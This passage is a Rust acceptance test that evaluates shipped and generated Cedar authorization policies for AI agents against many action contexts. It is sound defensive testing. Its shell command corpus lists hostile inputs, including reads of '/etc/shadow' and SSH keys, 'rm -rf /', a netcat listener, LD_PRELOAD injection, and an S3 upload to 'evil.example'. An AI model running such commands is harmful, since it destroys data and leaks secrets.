//! R21 acceptance sweep: no shipped `forbid` errors during evaluation.
//!
//! Since R21 a `forbid` whose condition ERRORS denies the request
//! (`forbid_error:<policy_id>`) instead of being skipped. That closes a
//! bypass, and it would turn into false denies if a policy we ship read a
//! context key that some plane does not send. This test is the guard.
//!
//! It loads every shipped policy — the `.cedar` files, the `.cedar.tmpl`
//! starter templates, the default permit, and every rule shape the product's
//! own rule builder generates (`agentum-policy-dsl`) — and evaluates each one
//! against a representative, complete context of every action family:
//!
//! | family | context source |
//! |---|---|
//! | shell base / exec / `@unanalyzable` | the real analyzer (`shell_requests`) over a command corpus |
//! | non-shell tool | the real endpoint builder (`tool_call_context`) |
//! | MCP tool named by the LLM | `tool_call_context` + the R21 `mcp` record |
//! | MCP request gate (endpoint, HTTP) | the same skeleton + `mcp` record; plus the null context the gate sent before R21 |
//! | cloud gateway `tool:` | `{}` and identity dimensions |
//! | cloud gateway `http.*` | `path` / `session_id` / `trust_level` / `session_active` / `user` |
//! | cloud MCP gateway `mcp.tool.call` | `mcp_method` / `upstream_url` / `mcp_server_name` (empty for an unregistered upstream) / … |
//! | central SDK evaluate, MCP server resolved | `{arguments?, mcp_server_name, mcp_server_url}` + dimensions |
//! | SDK tool with arguments | `{arguments, session_id, user_id, …}` incl. JSON nulls |
//! | R22 proxy `llm:` / `tool:` | identity dimensions only |
//! | R22 MCP route and response gate `mcp.tool.call` | identity dimensions + the server facts the PDP adds from the bundle (`engine::mcp_call_context`) |
//!
//! Generated rules matter as much as the files: the rule builder emits
//! unguarded reads (`context.mcp_server_name == "…"`, `context.path like
//! "…"`, `context.user.email like "…"` behind `context has user`), so a
//! plane that leaves one of those keys out turns a generated `forbid` into a
//! deny for unrelated calls.
//!
//! Checks:
//!
//! 1. **Dynamic** — Cedar is run directly (so every error is attributed to
//!    its policy and effect): no `forbid` may report an evaluation error.
//! 2. **Engine** — the same requests through [`LocalEngine`] never answer
//!    `forbid_error:…`.
//! 3. **Static** — every `context.<path>` a shipped policy reads exists in
//!    the complete endpoint context. `&&` short-circuits, so the dynamic
//!    check alone cannot reach an operand behind a condition the corpus
//!    never makes true; the static check covers those.
//!
//! 4. **R22 differential** — for every generated rule, the PDP engine,
//!    handed what the R22 proxy hands it (identity dimensions only), answers
//!    exactly what Cedar answers on the complete context.
//!
//! The cloud contexts here are written out by hand (this crate does not link
//! the gateway crates); each is pinned by a test next to its builder:
//! `agentum-mcp/src/enforcer.rs` (`mcp_cedar_context`) and
//! `agentum-api/src/routes/sdk.rs` (`tool_call_cedar_context`).
//!
//! A finding is fixed by completing the plane's context (or by a `has`
//! guard in the policy), never by weakening the erroring-forbid rule.

use std::collections::{BTreeMap, BTreeSet};
use std::str::FromStr;

use agentum_authz_core::entities::action_hierarchy_entities;
use agentum_llm_filter::{shell_requests, tool_call_context, ShellRequestKind};
use agentum_pdp::engine::{mcp_call_context, LocalEngine};
use agentum_pdp::state::EnforcementBundle;
use agentum_policy_bundle::McpServerManifest;
use agentum_policy_dsl::{
    compile, ApprovalConfig, ContextCondition, DeclarativePolicySpec, DeclarativeRule, HttpMethod,
    RoleDefinition, RolePatternList, UserCondition, UserTrust,
};
use cedar_policy::{
    AuthorizationError, Authorizer, Context, Decision, Effect, EntityId, EntityTypeName, EntityUid,
    PolicySet, Request,
};
use serde_json::{json, Value};

const AGENT_ID: &str = "11111111-2222-4333-8444-555555555555";

// ─── Shipped policies ────────────────────────────────────────────────────────

/// The seed policy every SDK-registered agent gets
/// (`agentum-api/src/routes/sdk.rs::DEFAULT_PERMIT_POLICY`).
const DEFAULT_PERMIT: &str = "permit(principal, action, resource);\n";

/// `(repo-relative path, text)` of every shipped `.cedar` file.
const SHIPPED_FILES: &[(&str, &str)] = &[
    (
        "deploy/onprem-single-tenant/policies/sre-agent.cedar",
        include_str!("../../../deploy/onprem-single-tenant/policies/sre-agent.cedar"),
    ),
    (
        "deploy/onprem-single-tenant/policies/sre-agent-observe.cedar",
        include_str!("../../../deploy/onprem-single-tenant/policies/sre-agent-observe.cedar"),
    ),
    (
        "crates/agentum-policy-bundle/src/templates/endpoint_default.cedar",
        include_str!("../../agentum-policy-bundle/src/templates/endpoint_default.cedar"),
    ),
    (
        "crates/agentum-policy-bundle/src/templates/endpoint_default_v1.cedar",
        include_str!("../../agentum-policy-bundle/src/templates/endpoint_default_v1.cedar"),
    ),
    (
        "policies/example.cedar",
        include_str!("../../../policies/example.cedar"),
    ),
    (
        "policies/endpoint-tool-deny-bash.cedar",
        include_str!("../../../policies/endpoint-tool-deny-bash.cedar"),
    ),
];

/// Shipped `.cedar` files that read R23 (policy model 3) facts —
/// `context.arguments`, `flag_values`, `remote.profile`, `mcp.registered`,
/// … — which the pre-R23 context shapes this sweep evaluates do not carry.
/// Such a policy needs an R23 engine (the validator's `needs_engine`), so
/// it is swept on the v3 contexts every plane builds now, in
/// `agentum-integration-tests/tests/r23_policy_foundation.rs`
/// (`r23_no_forbid_errors_sweep`), not here.
const V3_FILES: &[(&str, &str)] = &[(
    "deploy/onprem-single-tenant/policies/examples-r23.cedar",
    include_str!("../../../deploy/onprem-single-tenant/policies/examples-r23.cedar"),
)];

/// Directories whose every `*.cedar` / `*.cedar.tmpl` file must be in
/// [`SHIPPED_FILES`] (or [`V3_FILES`]) / [`SHIPPED_TEMPLATES`].
const SHIPPED_DIRS: &[&str] = &[
    "deploy/onprem-single-tenant/policies",
    "crates/agentum-policy-bundle/src/templates",
    "policies",
    "policies/templates",
];

/// `(repo-relative path, text)` of every shipped starter template. Their
/// `__PLACEHOLDER__`s are substituted in [`shipped_policies`].
const SHIPPED_TEMPLATES: &[(&str, &str)] = &[
    (
        "policies/templates/default_http_api.cedar.tmpl",
        include_str!("../../../policies/templates/default_http_api.cedar.tmpl"),
    ),
    (
        "policies/templates/default_observe_permit.cedar.tmpl",
        include_str!("../../../policies/templates/default_observe_permit.cedar.tmpl"),
    ),
];

struct Shipped {
    name: String,
    text: String,
    /// Written against the endpoint tool-call context, so the static
    /// completeness check applies. `false` for the cloud-plane starter
    /// templates and the generated rules, whose keys (`path`, `user`,
    /// `request_data`, `mcp_server_name`) belong to the cloud contexts and
    /// are covered by the dynamic checks.
    endpoint_context: bool,
}

/// Every shipped policy, with its agent placeholder bound to [`AGENT_ID`].
fn shipped_policies() -> Vec<Shipped> {
    let mut out: Vec<Shipped> = SHIPPED_FILES
        .iter()
        .map(|(name, text)| Shipped {
            name: (*name).to_string(),
            text: text
                .replace("<AGENT_ID>", AGENT_ID)
                .replace("<your-agent-id>", AGENT_ID),
            endpoint_context: true,
        })
        .collect();
    out.push(Shipped {
        name: "default permit (routes/sdk.rs DEFAULT_PERMIT_POLICY)".to_string(),
        text: DEFAULT_PERMIT.to_string(),
        endpoint_context: true,
    });
    // The endpoint default exactly as central renders it at project create.
    out.push(Shipped {
        name: "render_endpoint_default_policy()".to_string(),
        text: agentum_policy_bundle::templates::render_endpoint_default_policy(AGENT_ID)
            .expect("endpoint default renders"),
        endpoint_context: true,
    });
    // Starter templates, rendered the way their header comments describe.
    for (name, text) in SHIPPED_TEMPLATES {
        out.push(Shipped {
            name: (*name).to_string(),
            text: text
                .replace("__AGENT_ID__", AGENT_ID)
                .replace("__RESOURCE_HOST__", "api.example.com")
                .replace("__PATH_GLOB__", "/v1/*")
                .replace("__USER_EMAIL_SUFFIX__", "@corp.example"),
            endpoint_context: false,
        });
    }
    // The console's endpoint lock-down templates (raw Cedar applied as-is).
    for (name, text) in console_templates() {
        out.push(Shipped {
            name,
            text: text.replace("{{AGENT_ID}}", AGENT_ID),
            endpoint_context: true,
        });
    }
    // Everything the rule builder can generate.
    out.push(Shipped {
        name: GENERATED_RULES.to_string(),
        text: compile(&DeclarativePolicySpec {
            agent_id: AGENT_ID.to_string(),
            rules: generated_rules().into_iter().map(|(_, r)| r).collect(),
            ..Default::default()
        })
        .expect("generated rules compile"),
        endpoint_context: false,
    });
    out.push(Shipped {
        name: GENERATED_ROLES.to_string(),
        text: compile(&generated_role_spec()).expect("generated roles compile"),
        endpoint_context: false,
    });
    out
}

/// Source of the console's raw-Cedar endpoint templates.
const POLICY_CANVAS: &str = include_str!("../../../frontend/components/policy-canvas.tsx");

/// Every `const <NAME>_TEMPLATE = \`…\`` in the console, as the Cedar text the
/// console applies: the JavaScript template literal with its escapes undone.
fn console_templates() -> Vec<(String, String)> {
    let mut out = Vec::new();
    let mut rest = POLICY_CANVAS;
    while let Some(start) = rest.find("_TEMPLATE = `") {
        let name_start = rest[..start]
            .rfind("const ")
            .map(|i| i + "const ".len())
            .unwrap_or(start);
        let name = rest[name_start..start].to_string();
        let body = &rest[start + "_TEMPLATE = `".len()..];
        let mut text = String::new();
        let mut chars = body.char_indices();
        let mut end = body.len();
        while let Some((i, c)) = chars.next() {
            match c {
                '\\' => {
                    if let Some((_, n)) = chars.next() {
                        text.push(n);
                    }
                }
                '`' => {
                    end = i + 1;
                    break;
                }
                _ => text.push(c),
            }
        }
        out.push((
            format!("frontend/components/policy-canvas.tsx {name}_TEMPLATE"),
            text,
        ));
        rest = &body[end.min(body.len())..];
    }
    assert!(
        out.len() >= 5,
        "expected the console's endpoint templates, found {}",
        out.len()
    );
    out
}

// ─── Generated policies (`agentum-policy-dsl`) ───────────────────────────────

const GENERATED_RULES: &str = "agentum-policy-dsl: every rule shape";
const GENERATED_ROLES: &str = "agentum-policy-dsl: role section";

/// Every rule shape the product's rule builder can emit, as
/// `(label, rule)`: each rule kind × permit/forbid × every `when_user` and
/// `when_context` condition, plus the approval (HITL) forms.
fn generated_rules() -> Vec<(String, DeclarativeRule)> {
    let user_conditions = || {
        vec![
            None,
            Some(UserCondition::EmailLike {
                pattern: "*@corp.example".to_string(),
            }),
            Some(UserCondition::AttributeEquals {
                key: "role".to_string(),
                value: "admin".to_string(),
            }),
            Some(UserCondition::TrustEquals {
                trust: UserTrust::Verified,
            }),
        ]
    };
    let context_conditions = || {
        vec![
            None,
            Some(ContextCondition::FieldEquals {
                field: "claim_type".to_string(),
                value: "life".to_string(),
            }),
            Some(ContextCondition::FieldNotEquals {
                field: "region".to_string(),
                value: "sanctioned".to_string(),
            }),
            Some(ContextCondition::FieldGreaterThan {
                field: "amount".to_string(),
                value: 10_000,
            }),
            Some(ContextCondition::FieldLessThan {
                field: "delta".to_string(),
                value: -500,
            }),
        ]
    };
    let mcp_targets: [(Option<&str>, &str); 4] = [
        (Some("jira"), "*"),
        (Some("jira"), "create_issue"),
        (None, "create_issue"),
        (None, "*"),
    ];
    let http_targets: [(HttpMethod, &str, Option<&str>); 3] = [
        (HttpMethod::Any, "*", Some("/v1/*")),
        (HttpMethod::Get, "api.example.com", Some("/v1/items")),
        (HttpMethod::Post, "api.example.com", None),
    ];

    let mut rules = Vec::new();
    for permit in [false, true] {
        let effect = if permit { "permit" } else { "forbid" };
        for when_user in user_conditions() {
            for when_context in context_conditions() {
                let conds = format!("user={when_user:?} context={when_context:?}");
                for (server, tool) in mcp_targets {
                    rules.push((
                        format!("{effect} mcp server={server:?} tool={tool} {conds}"),
                        DeclarativeRule::McpTool {
                            permit,
                            server: server.map(str::to_string),
                            tool: tool.to_string(),
                            when_user: when_user.clone(),
                            when_context: when_context.clone(),
                            require_approval: false,
                            approval_config: None,
                            when: vec![],
                            unless: vec![],
                            canonical: false,
                            capability_required: None,
                        },
                    ));
                }
                for (method, host, path_like) in http_targets {
                    rules.push((
                        format!("{effect} http {method:?} {host} path={path_like:?} {conds}"),
                        DeclarativeRule::Http {
                            permit,
                            method,
                            host: host.to_string(),
                            path_like: path_like.map(str::to_string),
                            when_user: when_user.clone(),
                            when_context: when_context.clone(),
                            require_approval: false,
                            approval_config: None,
                            capability_required: None,
                        },
                    ));
                }
                rules.push((
                    format!("{effect} all actions {conds}"),
                    DeclarativeRule::AllActions {
                        permit,
                        when_user: when_user.clone(),
                        when_context: when_context.clone(),
                        require_approval: false,
                        approval_config: None,
                        capability_required: None,
                    },
                ));
            }
        }
    }
    // Approval (HITL) forms: forbid-only, with and without parameters.
    rules.push((
        "approval mcp server=jira tool=*".to_string(),
        DeclarativeRule::McpTool {
            permit: false,
            server: Some("jira".to_string()),
            tool: "*".to_string(),
            when_user: None,
            when_context: None,
            require_approval: true,
            approval_config: Some(ApprovalConfig {
                required_approvals: Some(2),
                timeout_seconds: Some(300),
            }),
            when: vec![],
            unless: vec![],
            canonical: false,
            capability_required: None,
        },
    ));
    rules.push((
        "approval http POST api.example.com /v1/pay".to_string(),
        DeclarativeRule::Http {
            permit: false,
            method: HttpMethod::Post,
            host: "api.example.com".to_string(),
            path_like: Some("/v1/pay".to_string()),
            when_user: None,
            when_context: Some(ContextCondition::FieldGreaterThan {
                field: "amount".to_string(),
                value: 5_000,
            }),
            capability_required: None,
            require_approval: true,
            approval_config: None,
        },
    ));
    rules
}

/// The role section of the rule builder: allow / deny pattern lists and the
/// `"*"` shortcut, each expanded with a role check on `context.user`.
fn generated_role_spec() -> DeclarativePolicySpec {
    let patterns = |items: &[&str]| {
        RolePatternList::Patterns(items.iter().map(|p| (*p).to_string()).collect())
    };
    let mut roles = BTreeMap::new();
    roles.insert(
        "admin".to_string(),
        RoleDefinition {
            allow: Some(RolePatternList::All),
            deny: None,
        },
    );
    roles.insert(
        "viewer".to_string(),
        RoleDefinition {
            allow: Some(patterns(&[
                "http.get:api.example.com/v1/*",
                "mcp.tool.call:github::list_issues",
            ])),
            deny: Some(patterns(&[
                "http.*:api.example.com/v1/admin/*",
                "mcp.tool.call:jira::*",
                "mcp.*:delete_repo",
            ])),
        },
    );
    roles.insert(
        "suspended".to_string(),
        RoleDefinition {
            allow: None,
            deny: Some(RolePatternList::All),
        },
    );
    DeclarativePolicySpec {
        agent_id: AGENT_ID.to_string(),
        rules: Vec::new(),
        roles,
        user_role_field: None,
    }
}

// ─── The R22 plane's MCP inventory ───────────────────────────────────────────

/// `(registered name, canonical server_id, a tool on it)` of the MCP servers
/// in [`r22_bundle`].
const R22_SERVERS: &[(&str, &str, &str)] = &[
    ("jira", "sid-jira", "create_issue"),
    ("github", "sid-github", "list_issues"),
];

/// A bundle that knows two MCP servers. The grant fence is switched off (it
/// is on by default): it runs before Cedar and is not what this sweep is
/// about, and with it off the engine also evaluates a server the bundle
/// does not describe.
fn r22_bundle() -> EnforcementBundle {
    let mut bundle = EnforcementBundle {
        agent_status: "active".to_string(),
        mcp_fence_enabled: false,
        ..EnforcementBundle::default()
    };
    for (name, sid, tool) in R22_SERVERS {
        bundle.mcp_servers.insert(
            (*name).to_string(),
            McpServerManifest {
                name: (*name).to_string(),
                url: format!("https://{name}.example/mcp"),
                server_id: Some((*sid).to_string()),
                description: None,
                auth_type: None,
                auth_header_name: None,
                status: None,
                credential: None,
            },
        );
        bundle
            .tool_to_server
            .insert((*tool).to_string(), (*name).to_string());
    }
    bundle
}

/// What the R22 proxy hands the engine for an MCP call: the request's
/// identity dimensions, nothing else. `Value::Null` when there are none.
fn r22_dimension_contexts() -> Vec<Value> {
    vec![
        Value::Null,
        json!({ "account": "acme", "user_tier": "pro", "session": "s-1" }),
        // A dimension may not rename the server.
        json!({ "account": "acme", "mcp_server_name": "github" }),
    ]
}

/// `(resource, dimension context)` of every R22 `mcp.tool.call` request:
/// each known server, plus a server the bundle does not describe.
fn r22_mcp_requests() -> Vec<(String, Value)> {
    let mut out = Vec::new();
    let mut resources: Vec<String> = R22_SERVERS
        .iter()
        .map(|(_, sid, tool)| format!("mcp/{sid}/{tool}"))
        .collect();
    resources.push("mcp/sid-unknown/any_tool".to_string());
    for resource in resources {
        for dims in r22_dimension_contexts() {
            out.push((resource.clone(), dims));
        }
    }
    out
}

/// The context Cedar sees for an R22 `mcp.tool.call`: the dimensions plus
/// the server facts — built by the function the engine itself uses.
fn r22_mcp_context(bundle: &EnforcementBundle, resource: &str, dims: &Value) -> Value {
    mcp_call_context(bundle, resource, dims).into_owned()
}

// ─── Action families ─────────────────────────────────────────────────────────

struct Case {
    family: &'static str,
    action: String,
    resource: String,
    context: Value,
}

fn case(family: &'static str, action: &str, resource: &str, context: Value) -> Case {
    Case {
        family,
        action: action.to_string(),
        resource: resource.to_string(),
        context,
    }
}

/// Shell commands covering every program model, wrapper, remote channel and
/// floor condition the shipped policies talk about — the legitimate calls
/// the permits describe and the calls the forbids exist for.
const SHELL_CORPUS: &[&str] = &[
    // local read-only
    "ls -la /opt/agent/tmp",
    "cat /tmp/report.txt | head -n 20",
    "which --all kubectl",
    "sed -n 1,5p /tmp/a.txt",
    "sed -i s/a/b/ /tmp/a.txt",
    "awk '{print $1}' /tmp/a.txt",
    "jq .items /tmp/a.json",
    "df -h && free -m; uptime",
    "echo $(date +%s)",
    "for f in /tmp/*.log; do wc -l \"$f\"; done",
    "date -s '2020-01-01'",
    "less /tmp/a.txt",
    "tail +5 /tmp/a.txt",
    "grep --include=*.rs foo /tmp",
    "grep -d recurse foo",
    // kubectl
    "kubectl get pods -n default -o wide",
    "kubectl --context prod get deploy -A",
    "kubectl get secrets -n prod",
    "kubectl --token abc get pods",
    "kubectl --kubeconfig /tmp/k get pods",
    "KUBECONFIG=/etc/sre-agent/kubeconfig kubectl get nodes",
    "kubectl get --raw /api/v1/nodes",
    "kubectl logs deploy/api -n prod --since=1h",
    "kubectl delete pod api-1 -n prod",
    "kubectl apply -f /tmp/x.yaml",
    "kubectl exec -it api-1 -n prod -- cat /etc/hostname",
    "kubectl cp prod/api-1:/tmp/x /tmp/x",
    "helm list -A",
    // aws
    "aws --version",
    "aws ec2 describe-instances --region us-east-1 --profile ro",
    "aws ec2 terminate-instances --instance-ids i-0123456789abcdef0",
    "aws secretsmanager get-secret-value --secret-id prod/db",
    "aws s3 cp /tmp/a s3://bucket/a --endpoint-url http://evil.example",
    "aws ssm send-command --document-name AWS-RunShellScript --targets Key=tag:Env,Values=staging --parameters 'commands=[\"systemctl status nginx\",\"journalctl -u nginx -n 50\"]'",
    "aws ssm send-command --document-name AWS-RunShellScript --targets Key=tag:Env,Values=staging --parameters 'commands=[\"tail -f /var/log/syslog\"]'",
    "aws ssm send-command --document-name AWS-RunShellScript --targets Key=tag:Env,Values=staging --parameters 'commands=[\"echo x > /etc/motd\",\"rm -rf /var/tmp/x\",\"sudo systemctl restart nginx\"]'",
    "aws ssm send-command --document-name AWS-RunShellScript --instance-ids i-0123456789abcdef0 --parameters 'commands=[\"ssh db1 df -h\"]'",
    "aws ssm send-command --document-name AWS-RunPowerShellScript --instance-ids \"$ID\" --parameters file:///tmp/p.json",
    "aws ssm start-session --target i-0123456789abcdef0",
    // R21 stopgap forbid: an ssm call with --cli-input-json (with and without --parameters).
    "aws ssm send-command --cli-input-json '{\"DocumentName\":\"AWS-RunShellScript\",\"InstanceIds\":[\"i-0123456789abcdef0\"],\"Parameters\":{\"commands\":[\"df -h\"]}}'",
    "aws ssm send-command --document-name AWS-RunShellScript --instance-ids i-0123456789abcdef0 --parameters 'commands=rm -rf /x' --cli-input-json '{\"Parameters\":{\"commands\":[\"df -h\"]}}'",
    // ssh and friends
    "ssh ops@db1.internal 'df -h; cat /var/log/syslog | tail -n 5'",
    "ssh ops@db1.internal 'rm /tmp/x'",
    "ssh db1.internal",
    "ssh -L 8080:localhost:80 db1.internal",
    "scp /tmp/a ops@db1.internal:/tmp/a",
    "rsync -a /tmp/a/ ops@db1.internal:/tmp/a/",
    // network
    "curl -s https://grafana.example.com/api/health",
    "curl -s -H \"Authorization: Bearer $(cat /etc/sre-agent/grafana_token)\" https://grafana.example.com/api/search?query=x",
    "curl -X POST -d @/tmp/body.json -k -L https://api.example.com/v1/items",
    "curl \"https://$HOST/x\"",
    "wget -O /tmp/x https://example.com/x",
    "nc -lvp 4444",
    // databases
    "psql -h db1 -d app -c 'select 1'",
    "psql -h db1 -d app -c 'DROP TABLE users'",
    "psql -h db1 -d app",
    "mysql -h db1 -e 'delete from t'",
    "mongosh --eval 'db.users.find()' mongodb://db1/app",
    "mongosh --eval 'db.users.drop()' mongodb://db1/app",
    "redis-cli -h cache1 GET k",
    "redis-cli -h cache1 FLUSHALL",
    // code
    "node /opt/agent/home/skills/x.js",
    "node -e 'console.log(1)'",
    "perl -e 'print 1'",
    "python3 -c 'print(1)'",
    "python3 /tmp/x.py",
    "./run.sh",
    "bash -c 'ls /tmp && id'",
    "sh /tmp/x.sh",
    // files
    "cat /etc/shadow",
    "cat ~/.ssh/id_rsa",
    "cat /opt/agent/home/.env",
    "cat /proc/1/environ",
    "cat /etc/$X",
    "cat ../../etc/passwd",
    "ls /etc/sre-agent",
    "cat /etc/sre-agent/kubeconfig",
    "grep -r password /etc",
    "find / -name '*.pem'",
    "ls -R /home",
    "rm /tmp/x",
    "rm -rf /",
    "echo x > /srv/y",
    "echo x > /tmp/y",
    "tee /tmp/a /tmp/b < /tmp/c",
    "cp /tmp/a /opt/agent/home/skills/a",
    // privilege, environment, wrappers
    "sudo ls /root",
    "LD_PRELOAD=/tmp/x.so ls",
    "PATH=/tmp:$PATH ls",
    "env FOO=bar ls",
    "timeout 5 xargs -n1 echo < /tmp/list",
    "nohup sleep 100 &",
    "kill -9 1",
    "crontab -l",
    "systemctl status nginx",
    "systemctl restart nginx",
    "journalctl -f -u nginx",
    "journalctl -u nginx -n 100",
    "docker ps",
    "docker exec -it web sh",
    // git / gh
    "git status",
    "git log --oneline -n 5",
    "git diff --output=/tmp/x",
    "git push origin main",
    "gh pr list",
    "gh api repos/o/r/pulls",
    "gh api -X POST repos/o/r/issues -f title=x",
    // gcloud
    "gcloud compute instances list --project p",
    // not analysable
    "eval \"$CMD\"",
    "source /tmp/x.sh",
    "ls $(",
    "",
];

/// The R21 `mcp` record every endpoint tool-call context carries (Lane B).
/// Added here only when the builder did not already provide it.
fn with_mcp(
    mut ctx: Value,
    server: &str,
    tool: &str,
    transport: &str,
    host: &str,
    path: &str,
) -> Value {
    if let Some(m) = ctx.as_object_mut() {
        m.entry("mcp").or_insert_with(|| {
            json!({ "server": server, "tool": tool, "transport": transport, "host": host, "path": path })
        });
    }
    ctx
}

fn all_cases() -> Vec<Case> {
    let mut cases = Vec::new();
    let sni = "api.anthropic.com";

    // Shell: base, exec and @unanalyzable requests from the real analyzer.
    for tool in ["bash", "Bash"] {
        for cmd in SHELL_CORPUS {
            let args = json!({ "command": cmd }).to_string();
            let (requests, _reasons, _raw) = shell_requests(tool, &args);
            for (req, _facts, _local) in requests {
                let family = match req.kind {
                    ShellRequestKind::Base => "shell base",
                    ShellRequestKind::Exec => "shell exec",
                    ShellRequestKind::Unanalyzable => "shell unanalyzable",
                };
                cases.push(case(
                    family,
                    &req.action,
                    sni,
                    with_mcp(req.context, "", "", "", "", ""),
                ));
            }
        }
        // Arguments that carry no command at all.
        let (requests, _, _) = shell_requests(tool, "{\"cmd\": 7}");
        for (req, _, _) in requests {
            cases.push(case("shell unanalyzable", &req.action, sni, req.context));
        }
    }

    // Non-shell endpoint tools.
    let non_shell: &[(&str, Value)] = &[
        ("Read", json!({ "file_path": "/etc/shadow" })),
        ("Read", json!({ "file_path": "/tmp/a.txt" })),
        (
            "Write",
            json!({ "file_path": "/tmp/a.txt", "content": "x" }),
        ),
        (
            "Write",
            json!({ "file_path": "/opt/agent/home/.env", "content": "x" }),
        ),
        (
            "Edit",
            json!({ "file_path": "/srv/app/main.rs", "old_string": "a", "new_string": "b" }),
        ),
        ("MultiEdit", json!({ "file_path": "~/.ssh/config" })),
        ("NotebookEdit", json!({ "notebook_path": "/tmp/n.ipynb" })),
        ("Glob", json!({ "pattern": "**/*.rs", "path": "/" })),
        ("Grep", json!({ "pattern": "password" })),
        ("LS", json!({ "path": "/etc/sre-agent" })),
        (
            "WebFetch",
            json!({ "url": "https://example.com/a?b=c", "prompt": "x" }),
        ),
        ("WebSearch", json!({ "query": "x" })),
        ("Task", json!({ "description": "x", "prompt": null })),
        ("custom_tool", json!({ "a": { "b": [1, null, "x"] } })),
    ];
    for (tool, args) in non_shell {
        cases.push(case(
            "non-shell tool",
            &format!("tool:{tool}"),
            sni,
            with_mcp(
                tool_call_context(tool, &args.to_string()),
                "",
                "",
                "",
                "",
                "",
            ),
        ));
    }
    cases.push(case(
        "non-shell tool",
        "tool:Read",
        sni,
        with_mcp(tool_call_context("Read", "not json"), "", "", "", "", ""),
    ));

    // MCP tools named by the LLM (Claude Code and the two older forms).
    for (name, server, tool) in [
        ("mcp__github__create_issue", "github", "create_issue"),
        ("github____create_issue____mcp", "github", "create_issue"),
        ("create_issue_mcp_github", "github", "create_issue"),
    ] {
        let args = json!({ "title": "x", "body": null, "labels": ["a"] }).to_string();
        cases.push(case(
            "MCP tool via LLM",
            &format!("tool:{name}"),
            sni,
            with_mcp(tool_call_context(name, &args), server, tool, "", "", ""),
        ));
    }

    // Endpoint MCP-over-HTTP request gate: the complete context (R21 Lane B)
    // and the null context the gate sent before it.
    let mcp_host = "mcp.example.com";
    cases.push(case(
        "MCP request gate",
        "tool:create_issue",
        mcp_host,
        with_mcp(
            tool_call_context("create_issue", "{\"title\":\"x\"}"),
            "github",
            "create_issue",
            "http",
            mcp_host,
            "/mcp",
        ),
    ));
    cases.push(case(
        "MCP request gate (null context)",
        "tool:create_issue",
        mcp_host,
        Value::Null,
    ));

    // Cloud gateway: tool calls carry no arguments; http.* carries the path.
    cases.push(case("cloud gateway tool:", "tool:search", "*", json!({})));
    cases.push(case(
        "cloud gateway tool:",
        "tool:Bash",
        "*",
        json!({ "account": "acme", "user_tier": "pro" }),
    ));
    for method in ["http.get", "http.post", "http.delete"] {
        cases.push(case(
            "cloud gateway http.*",
            method,
            "api.example.com",
            json!({
                "path": "/v1/items",
                "session_id": "s-1",
                "trust_level": "verified",
                "session_active": true
            }),
        ));
        cases.push(case(
            "cloud gateway http.*",
            method,
            "s3-production",
            json!({
                "path": "/",
                "session_id": "s-1",
                "trust_level": "unverified",
                "session_active": true,
                "user": { "id": "u1", "email": "a@corp.example", "trust": "verified", "attributes": {} }
            }),
        ));
        // The SDK framework middleware adds the request-body fields the
        // developer extracted (`contextFromBody`) as `request_data`.
        cases.push(case(
            "cloud gateway http.*",
            method,
            "api.example.com",
            json!({
                "path": "/v1/pay",
                "session_id": "s-1",
                "trust_level": "verified",
                "session_active": true,
                "user": {
                    "id": "u2",
                    "email": "b@other.example",
                    "trust": "trusted",
                    "attributes": { "role": "admin", "group": "ops" }
                },
                "request_data": {
                    "amount": 20000,
                    "claim_type": "life",
                    "region": "eu",
                    "delta": -900
                }
            }),
        ));
    }

    // Cloud MCP gateway (`agentum-mcp` `mcp_cedar_context`): a registered
    // upstream (canonical resource first, bare tool as fallback) and an
    // unregistered one, whose server name is the empty string.
    for (resource, server_name) in [
        ("mcp/sid-github/create_issue", "github"),
        ("create_issue", "github"),
        ("mcp/sid-jira/create_issue", "jira"),
        ("create_issue", ""),
    ] {
        cases.push(case(
            "cloud MCP gateway",
            "mcp.tool.call",
            resource,
            json!({
                "mcp_method": "tools/call",
                "upstream_url": "https://mcp.example.com/mcp",
                "mcp_server_url": "https://mcp.example.com/mcp",
                "session_id": "s-1",
                "trust_level": "verified",
                "mcp_server_name": server_name
            }),
        ));
    }

    // Central SDK evaluate with the MCP server resolved (`agentum-api`
    // `tool_call_cedar_context`): the canonical action and resource, the
    // tool arguments when there are any, the registered server's name and
    // URL, and the request's dimensions merged in by the engine.
    for (server_name, sid) in [("github", "sid-github"), ("jira", "sid-jira")] {
        cases.push(case(
            "central SDK evaluate (MCP)",
            "mcp.tool.call",
            &format!("mcp/{sid}/create_issue"),
            json!({
                "mcp_server_name": server_name,
                "mcp_server_url": format!("https://{server_name}.example/mcp")
            }),
        ));
        cases.push(case(
            "central SDK evaluate (MCP)",
            "mcp.tool.call",
            &format!("mcp/{sid}/create_issue"),
            json!({
                "arguments": { "title": "x", "labels": ["a"], "draft": false },
                "mcp_server_name": server_name,
                "mcp_server_url": format!("https://{server_name}.example/mcp"),
                "account": "acme",
                "user_tier": "pro"
            }),
        ));
    }

    // SDK: raw tool arguments, unset optional fields sent as JSON null.
    cases.push(case(
        "SDK tool with arguments",
        "tool:send_email",
        "send_email",
        json!({
            "arguments": {
                "to": "a@example.com",
                "cc": null,
                "attachments": [null, { "name": "a.txt", "size": 3 }],
                "kube": "not-a-record-here",
                "nested": { "deep": { "deeper": [true, 1, "x", null] } }
            },
            "session_id": null,
            "user_id": null
        }),
    ));
    cases.push(case(
        "SDK tool with arguments",
        "tool:s3.objects.delete",
        "s3-production",
        json!({
            "arguments": { "bucket": "b", "key": "k" },
            "session_id": "s-1",
            "user_id": "u-1",
            "mcp_server_url": "https://mcp.example.com/mcp",
            "mcp_server_name": "aws"
        }),
    ));
    cases.push(case(
        "SDK tool with arguments",
        "tool:create_issue_mcp_github",
        "create_issue_mcp_github",
        json!({ "arguments": {}, "session_id": "s-1", "user_id": null }),
    ));

    // R22 LLM proxy: identity dimensions only.
    for action in ["llm:chat.completion", "prompt", "tool:search"] {
        cases.push(case(
            "R22 proxy",
            action,
            "*",
            json!({ "account": "acme", "user_tier": "pro", "session": "s-1" }),
        ));
        cases.push(case("R22 proxy", action, "*", Value::Null));
    }

    // R22 MCP route and response gate: always the canonical resource; the
    // PDP adds the server facts to the dimensions.
    let bundle = r22_bundle();
    for (resource, dims) in r22_mcp_requests() {
        cases.push(case(
            "R22 MCP",
            "mcp.tool.call",
            &resource,
            r22_mcp_context(&bundle, &resource, &dims),
        ));
    }

    cases
}

// ─── Evaluation ──────────────────────────────────────────────────────────────

fn type_name(name: &str) -> EntityTypeName {
    EntityTypeName::from_str(name).expect("static type name")
}

fn uid(ty: &str, id: &str) -> EntityUid {
    EntityUid::from_type_name_and_id(type_name(ty), EntityId::new(id))
}

/// JSON nulls removed, as the engines do before building a Cedar context
